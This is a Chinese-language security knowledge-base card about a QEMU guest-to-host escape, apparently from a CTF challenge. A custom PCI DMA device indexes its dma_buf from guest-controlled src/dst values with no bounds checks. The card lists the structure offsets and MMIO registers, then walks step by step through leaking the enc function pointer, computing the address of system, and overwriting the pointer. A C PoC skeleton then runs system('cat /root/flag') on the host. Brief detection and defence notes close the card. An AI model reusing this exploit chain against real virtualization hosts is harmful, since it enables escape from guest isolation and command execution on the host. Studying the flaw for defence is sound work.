---
id: binary-pwn-sandbox-escape-qemu-dma-buffer-oob-enc-funcptr-system
title: QEMU 自定义 PCI DMA 设备 dma_buf 越界读写：src/dst 索引无边界检查，泄露并覆写 enc 函数指针为 system 完成宿主逃逸
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: qemu-dma-buffer-oob-enc-funcptr-escape
tags:
- qemu
- virtualization
- escape
- pci
- dma
- mmio
- oob
- function-pointer
- sandbox-escape
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1248
  verified_at: '2026-12-14T12:44:43+08:00'
  notes: 已对照原文与图01核对：设备状态结构体(dma_buf 偏移0xBB8 4096字节/enc 0x1BB8/dma 0xB68)、MMIO 0x80 src/0x88 dst/0x90 cnt/0x98 cmd、timer 回调 idx=(u32)(src-0x40000) 或 dst-0x40000 无边界、cmd&2 读设备/cmd&4 先调 enc、cmd&1 写设备、cpu_physical_memory_rw 用 guest 物理地址均与原文一致；泄露 enc→基址→system plt、覆写 enc 后 cmd=7 触发 system(cmd) 的利用流程与原文一致。与同路径 ccb-dev MMIO buffer[index] 卡为不同设备/不同漏洞点，独立成卡合理。未验证点：原文未给完整 exp，PoC 为骨架且未复跑；多次 DMA 间 cmd 状态复位依赖实现，卡片已注明；无组件受影响版本。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-qemu-dma-buffer-oob-enc-funcptr-system/
draft: false
kb_aliases:
- QEMU DMA 设备逃逸
- dma_buf 越界读写
- enc 函数指针覆写
- DMA 寄存器逃逸
- QEMU 自定义设备函数指针劫持
---

## 一句话结论

QEMU 自定义 PCI 设备的 DMA 实现中，guest 通过 MMIO 寄存器设置 `src`/`dst`/`cnt`/`cmd`，定时器回调以 `idx = src - 0x40000`（或 `dst - 0x40000`）直接索引固定大小 `dma_buf[4096]`，索引与长度均无边界检查；guest root 可借此越界读泄露紧邻 `dma_buf` 的 `enc` 函数指针、算出 QEMU 基址与 `system` 地址，再越界把 `enc` 改写为 `system`、把命令写入 `dma_buf`，最后以 `cmd&4` 触发 `enc(buf, cnt)` 即 `system("cat /root/flag")`，在宿主 qemu 进程执行命令完成虚拟机逃逸。

## 原理

- **设备结构**：设备状态结构体（sizeof 约 0x1BD0）中 `dma_buf` 为 4096 字节（偏移 0xBB8），其后偏移 0x1BB8 处是函数指针 `enc`，再后是 `dma_mask`；`dma` 状态（`src`/`dst`/`cnt`/`cmd`）在偏移 0xB68。
- **MMIO 寄存器协议**：`mmio_write` 按 `addr` 把 `value` 写入 `dma` 字段——`0x80` 写 `src`、`0x88` 写 `dst`、`0x90` 写 `cnt`、`0x98` 写 `cmd` 并在 `cmd&1` 时 `timer_mod` 触发 `dma_timer`（定时器回调在另一线程执行）。
- **DMA 定时器回调**（越界根源）：
  - `cmd&2`（设备→guest）：`idx = (u32)(src - 0x40000)`，`addr = &dma_buf[idx]`；若 `cmd&4` 先执行 `enc(addr, cnt)`，再 `cpu_physical_memory_rw(dst, addr, cnt, 1)` 拷到 guest 物理地址 `dst`。
  - 仅 `cmd&1`（guest→设备）：`idx = (u32)(dst - 0x40000)`，`cpu_physical_memory_rw(src, &dma_buf[idx], cnt, 0)` 从 guest 物理地址 `src` 拷入 `dma_buf[idx]`。
  - `idx` 只做 `-0x40000` 减法、`cnt` 不做上限，二者都由 guest 控制，因此可相对 `dma_buf` 任意前后越界读写，且长度任意。
- **泄露**：取 `src = 0x40000 + (0x1BB8 - 0xBB8) = 0x41000`（即 `dma_buf + 0x1000`）、`cmd=3`，把 `enc` 指针读到 guest 物理 `dst`；由 `enc` 在 QEMU 二进制中的固定偏移得 PIE 基址，进而算出 `system`（原文用 system plt）地址。
- **覆写与触发**：取 `dst = 0x40000`、`cmd=1` 把命令串（如 `cat /root/flag`）经 guest 物理 `src` 写进 `dma_buf` 起始；再取 `dst = 0x41000`、`cmd=1` 把 `system` 地址写进 `enc`；最后取 `src = 0x40000`（指向 `dma_buf` 起始）、`cnt` 任意、`cmd=7`（`1|2|4`），回调执行 `enc(dma_buf, cnt)`，即 `system("cat /root/flag")`。
- **物理地址转换**：`cpu_physical_memory_rw` 的参数是 guest 物理地址，exp 需先分配缓冲区并把虚拟地址转为物理地址（guest root 读 `/proc/$pid/pagemap`）。
- **为什么成立**：设备模拟代码运行在宿主 qemu 用户态进程内，`dma_buf` 相邻的设备函数指针被 guest 可控索引越界覆盖后，定时器回调就成为任意函数调用点；`enc` 的原型 `void (*)(void*, uint32)` 与 `system(const char*)` 调用约定兼容，第一个参数正好是 `dma_buf` 命令串。

## 触发条件

- QEMU 启动参数加载了该自定义 DMA PCI 设备（`-device <dev>`），guest 可看到对应 PCI 设备（Class 00ff）。
- guest 内为 root，可 mmap 设备 BAR（`/sys/devices/pci0000:00/0000:00:04.0/resource0`，示例大小 0x100000）并读写 MMIO。
- 设备 DMA 回调的 `src`/`dst` 索引与 `cnt` 无边界检查（本例为 `idx = value - 0x40000`）。
- 宿主 qemu 为 PIE 且可泄露地址，或地址可预测；宿主进程未启用阻断命令执行的 sandbox/`-sandbox`。

## 利用步骤

1. guest 内枚举 PCI 设备，mmap `resource0`，封装 `mmio_write(addr, value)`（`0x80 src`、`0x88 dst`、`0x90 cnt`、`0x98 cmd`）。
2. 分配源/目的缓冲区并读 `/proc/self/pagemap` 把虚拟地址转成物理地址。
3. 越界读：`cmd=3`、`src=0x41000`（`dma_buf+0x1000`）、`dst=<物理输出buf>`、`cnt=8`，读出 `enc` 指针；按二进制偏移求基址与 `system` 地址。
4. 越界写命令串：`cmd=1`、`dst=0x40000`（`dma_buf+0`）、`src=<物理命令buf>`、`cnt=len(cmd)+1`。
5. 越界写函数指针：`cmd=1`、`dst=0x41000`、`src=<物理 system 地址 buf>`、`cnt=8`。
6. 触发：`cmd=7`、`src=0x40000`（`dma_buf` 起始）、`cnt` 任意（如 1），定时器回调调用 `enc(dma_buf, cnt)` → `system("cat /root/flag")`，输出/回连在宿主。每次 DMA 由定时器异步完成，多次操作间按目标实现确认 `cmd` 状态（原文流程可连续多次 DMA）。

## PoC

```c
// guest 内 root，mmio 为 resource0 映射；p2p() 为 /proc/self/pagemap 虚拟地址转物理地址
volatile uint64_t *mmio;
#define DMA_SRC 0x80
#define DMA_DST 0x88
#define DMA_CNT 0x90
#define DMA_CMD 0x98

void dma_write(uint64_t src, uint64_t dst, uint64_t cnt, uint64_t cmd) {
    mmio[DMA_SRC/8] = src; mmio[DMA_DST/8] = dst;
    mmio[DMA_CNT/8] = cnt; mmio[DMA_CMD/8] = cmd;   // cmd&1 触发 timer
}

// 1) 越界读 enc 指针（dma_buf 偏移 0x1000 处）
uint64_t out;
dma_write(0x40000 + 0x1000, p2p(&out), 8, 3);       // cmd=3: dma_buf -> guest
uint64_t enc = out;
uint64_t base = enc - ENC_OFFSET;                    // ENC_OFFSET 从二进制取
uint64_t system_addr = base + SYSTEM_PLT_OFFSET;

// 2) 命令串写入 dma_buf 起始
char cmd[] = "cat /root/flag";
dma_write(p2p(cmd), 0x40000, sizeof(cmd), 1);        // cmd=1: guest -> dma_buf

// 3) enc 覆写为 system
dma_write(p2p(&system_addr), 0x40000 + 0x1000, 8, 1);

// 4) 触发 enc(dma_buf, cnt) == system("cat /root/flag")
dma_write(0x40000, 0, 1, 7);                         // cmd=7: 1|2|4
```

## 变体与关联

- 同为 QEMU 自定义设备逃逸、但原语不同：CMB MMIO 偏移越界覆写 `dma_timer` 的 `cb/opaque` 见 [[binary-pwn-sandbox-escape-qemu-vexx-cmb-offset-oob-timer-callback-escape]]；MMIO 寄存器协议内置后门见 [[binary-pwn-sandbox-escape-qemu-custom-device-mmio-backdoor-command]]；MMIO 堆菜单 UAF/tcache 投毒覆写 GOT 见 [[binary-pwn-sandbox-escape-qemu-mmio-heap-menu-uaf-tcache-got-backdoor]]。
- 变体：`enc` 可换成设备结构中其它函数指针（timer `cb`、MMIO ops、QOM 虚表）；若 `enc` 原型不匹配可先写 `opaque` 类成员或改用栈迁移 gadget；泄露可改用 `cmd=3` 读其它相邻字段（如 `dma_mask`、堆指针）。
- 边界：设备代码有 `idx/cnt` 边界检查、宿主开启 `-sandbox`/seccomp、guest 无 root 无法 mmap BAR 或读 pagemap、QEMU 非 PIE 且地址固定但函数被裁剪时，利用需相应调整。

## 检测与防御

- 检测：guest 内对 PCI resource 的异常 mmap 与 MMIO 写入序列（`0x80/0x88/0x90/0x98` 寄存器被大量写入）；QEMU 进程崩溃或 `system` 调用出现异常父进程；设备 DMA 描述符超出 `dma_buf` 范围。
- 防御：设备代码对 `src/dst/cnt` 做范围校验（`idx + cnt <= sizeof(dma_buf)`）；移除不必要的设备函数指针或改用不可写常量；QEMU 启用 `-sandbox`/seccomp 限制宿主系统调用；生产环境不加载自定义/调试设备；guest 最小权限（非 root 不可访问 PCI resource）。
